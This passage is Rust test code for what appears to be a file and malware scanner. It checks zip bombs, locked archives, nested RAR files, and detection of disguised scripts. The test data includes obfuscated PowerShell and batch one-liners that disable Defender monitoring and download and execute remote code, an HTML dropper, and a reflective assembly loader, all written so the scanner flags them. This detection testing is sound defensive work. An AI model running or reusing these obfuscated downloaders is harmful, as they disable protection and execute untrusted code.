    std::fs::write(&p, packed(&[("zero.bin", vec![0; 97 << 20]), ("z.exe", exe("DEF"))], false)).unwrap();
    let began = std::time::Instant::now();
    let (i, _) = inside::open(&p, "bomb.zip", true, "").unwrap();
    assert!(!i.whole && i.why.contains("more than") && i.things.len() == 1 && began.elapsed() < Duration::from_secs(20), "{i:?}");
    // Blown up until nobody looks.
    let big = dir.path().join("big.exe");
    std::fs::write(&big, exe("x")).unwrap();
    std::fs::File::options().write(true).open(&big).unwrap().set_len(signs::BLOWN + 4096).unwrap();
    let r = read(blank("big.exe".into(), &big, ""), Some(&big), false);
    assert_eq!((r.level, r.safe), (Watch, false), "{:?}", r.signs);
    std::fs::write(&p, packed(&[("big.exe", std::fs::read(&big).unwrap())], false)).unwrap();
    assert_eq!(read(blank("b.zip".into(), &p, ""), Some(&p), false).level, Watch);
}

#[test]
fn a_password_opens_it_and_a_wrong_one_says_so() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("x");
    let miner = exe(&"strat~um+tcp://pool.example:3333 xm~rig rand~omx".replace('~', ""));
    for (what, bytes) in [("zip", packed(&[("a.exe", miner.clone())], true)), ("7z", seven(&[("a.exe", miner.clone())], "secret"))] {
        std::fs::write(&p, bytes).unwrap();
        assert!(inside::open(&p, what, false, "").unwrap().0.locked, "{what}");
        assert!(inside::open(&p, what, false, "nope").is_err(), "{what}");
        let (i, signs) = inside::open(&p, what, false, "secret").unwrap();
        assert!(i.whole && !i.locked && signs.iter().any(|s| s.threat == Some(Miner)), "{what} {i:?}");
    }
}

#[test]
fn what_looks_harmless_and_is_not_called_safe() {
    let dir = tempfile::tempdir().unwrap();
    let mut c = Count(0, vec![]);
    let mut look = |name: &str, bytes: Vec<u8>, level: Level, threat: Option<Threat>| {
        let p = dir.path().join("x");
        std::fs::write(&p, bytes).unwrap();
        c.must(name, &read(blank(name.into(), &p, ""), Some(&p), false), level, threat, Some(false));
    };
    for n in ["old.com", "page.html", "drawing.svg", "help.chm", "note.one", "site.url", "disk.vhd", "app.appref-ms", "tool.ahk", "letter.rtf", "x.pyc", "pack.cab", "pack.zst", "app.dmg", "tool.deb", "start.scf", "console.msc", "table.iqy"] {
        look(n, b"something NEXUS cannot read".to_vec(), Quiet, None);
    }
    let t = |s: &str| s.replace('~', "");
    use base64::{Engine, engine::general_purpose::STANDARD};
    let wide = |s: &str| STANDARD.encode(t(s).encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>());
    let evil = "Set-MpPreference -DisableRealtime~Monitoring $true; IEX (New-Object Net.WebClient).Download~String('http://x/a')";
    look("coded.ps1", format!("powershell -EncodedCommand {}", wide(evil)).into_bytes(), Danger, Some(Downloader));
    look("coded.bat", format!("@powershell -w hidden -enc {}", wide(evil)).into_bytes(), Danger, Some(Downloader));
    look("pieces.ps1", t("$a='Download~Str'+'ing('; Set-MpPreference -Disable`Realtime`Monitoring $true; i`e`x (New-Object Net.WebClient).('Down'+'load~String('))").into_bytes(), Danger, Some(Downloader));
    look("carets.cmd", t("p^o^w^e^r^shell Set-MpPreference -Disable^Realtime^Monitoring $true; Invoke-Exp^ression (New-Object Net.WebClient).Down^load~String('http://x')").into_bytes(), Danger, Some(Downloader));
    look("invoice.html", t("<script>var b='TVqQ~AAMAAAAEAAAA//8AALgAAAA';var x=new Blob([atob(b)]);a.href=URL.createObjectURL(x);a.download='i.exe';a.click()</script>").into_bytes(), Danger, Some(Dropper));
    look("load.ps1", t("$b='TVqQ~AAMAAAAEAAAA//8AALgAAAA';[Reflection.Assembly]::Load([Convert]::FromBase64String($b)).EntryPoint.Invoke($null,$null)").into_bytes(), Danger, Some(Dropper));
    // ── and the same words in honest hands
    look("viewer.html", b"<script>const b=new Blob([text]);a.download='notes.txt'</script>".to_vec(), Quiet, None);
    look("picture.html", format!("<img src=\"data:image/png;base64,{}\">", STANDARD.encode(vec![9u8; 4000])).into_bytes(), Quiet, None);
    look("greet.ps1", format!("powershell -EncodedCommand {}", wide("Write-Host 'Good morning to everybody'")).into_bytes(), Quiet, None);
    look("join.js", b"const a = 'one' + 'two'; console.log(`${a}`)".to_vec(), Quiet, None);
    println!("{} cases", c.0);
    assert!(c.1.is_empty(), "{:#?}", c.1);
}

/// A RAR of version 5 with files that are not pressed together, written here: there is no free program that makes one.
fn rar(files: &[(&str, &[u8])]) -> Vec<u8> {
    fn crc(b: &[u8]) -> u32 {
        let mut c = flate2::Crc::new();
        c.update(b);
        c.sum()
    }
    fn num(mut n: u64) -> Vec<u8> {
        let mut o = vec![];
        loop {
            let b = (n & 0x7F) as u8;
            n >>= 7;
            if n == 0 { o.push(b); return o; }
            o.push(b | 0x80);
        }
    }
    fn block(body: Vec<u8>) -> Vec<u8> {
        let all = [num(body.len() as u64), body].concat();
        [crc(&all).to_le_bytes().to_vec(), all].concat()
    }
    let mut out = b"Rar!\x1A\x07\x01\x00".to_vec();
    out.extend(block([num(1), num(0), num(0)].concat()));
    for (n, b) in files {
        out.extend(block([num(2), num(2), num(b.len() as u64), num(4), num(b.len() as u64), num(0x20), crc(b).to_le_bytes().to_vec(), num(0), num(0), num(n.len() as u64), n.as_bytes().to_vec()].concat()));
        out.extend_from_slice(b);
    }
    out.extend(block([num(5), num(0), num(0)].concat()));
    out
}
#[test]
fn a_rar_in_a_zip_is_opened_too() {
    let dir = tempfile::tempdir().unwrap();
    let p = dir.path().join("x");
    let miner = exe(&"strat~um+tcp://pool.example:3333 xm~rig rand~omx".replace('~', ""));
    let r = rar(&[("read me.txt", b"hello"), ("bin/core.exe", &miner)]);
    for (name, bytes) in [("tool.rar", r.clone()), ("tool.zip", packed(&[("in/tool.rar", r)], false))] {
        std::fs::write(&p, bytes).unwrap();
        let r = read(blank(name.into(), &p, ""), Some(&p), false);
        let i = r.inside.as_ref().unwrap();
        // Where no program of the computer opens a RAR, that is said, and nothing is promised.
        if i.looked < 2 {
            println!("no RAR here: {}", i.why);
            assert!(!i.whole && !r.safe && cfg!(windows), "{i:?}");
            continue;
        }
        assert_eq!((r.level, r.threat), (Danger, Some(Miner)), "{i:?}");
    }
}
